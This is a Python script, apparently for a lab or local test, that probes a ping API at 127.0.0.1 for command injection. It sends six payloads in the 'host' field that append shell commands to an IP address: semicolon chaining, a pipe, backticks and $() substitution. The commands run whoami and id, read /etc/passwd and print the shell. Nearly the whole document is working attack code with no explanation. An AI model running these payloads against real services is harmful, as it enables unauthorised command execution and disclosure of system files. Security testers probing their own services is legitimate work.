import requests
import json
import sys

target_url = "http://127.0.0.1:4001/api/ping"

def test_endpoint(payload):
    data = {"host": payload}
    try:
        response = requests.post(target_url, json=data, timeout=5)
        return response.json()
    except Exception as e:
        return {"error": str(e)}

# Test 1: Basic command injection with chaining
print("[+] Test 1: Command chaining with semicolon")
result = test_endpoint("8.8.8.8; whoami")
print(f"Response keys: {result.keys()}")
print(f"Stdout preview: {result.get('stdout', '')[:200]}")
print(f"Stderr preview: {result.get('stderr', '')[:200]}\n")

# Test 2: Using pipe to capture info
print("[+] Test 2: Pipe to cat /etc/passwd (truncated)")
result = test_endpoint("8.8.8.8 | head -c 500 /etc/passwd")
print(f"Stdout preview: {result.get('stdout', '')[:300]}\n")

# Test 3: Backticks command substitution
print("[+] Test 3: Backticks command substitution")
result = test_endpoint("8.8.8.8; `id`")
print(f"Stdout preview: {result.get('stdout', '')[:200]}\n")

# Test 4: Parentheses/brackets injection
print("[+] Test 4: Command substitution with $(cmd)")
result = test_endpoint("8.8.8.8; echo $(id)")
print(f"Stdout preview: {result.get('stdout', '')[:200]}\n")

# Test 5: Reading sensitive files
print("[+] Test 5: Attempting to read /etc/passwd line count")
result = test_endpoint("8.8.8.8; wc -l /etc/passwd")
print(f"Stdout preview: {result.get('stdout', '')[:200]}\n")

# Test 6: Check for shell environment
print("[+] Test 6: Environment check with echo $SHELL")
result = test_endpoint("8.8.8.8; echo $SHELL")
print(f"Stdout preview: {result.get('stdout', '')[:200]}\n")
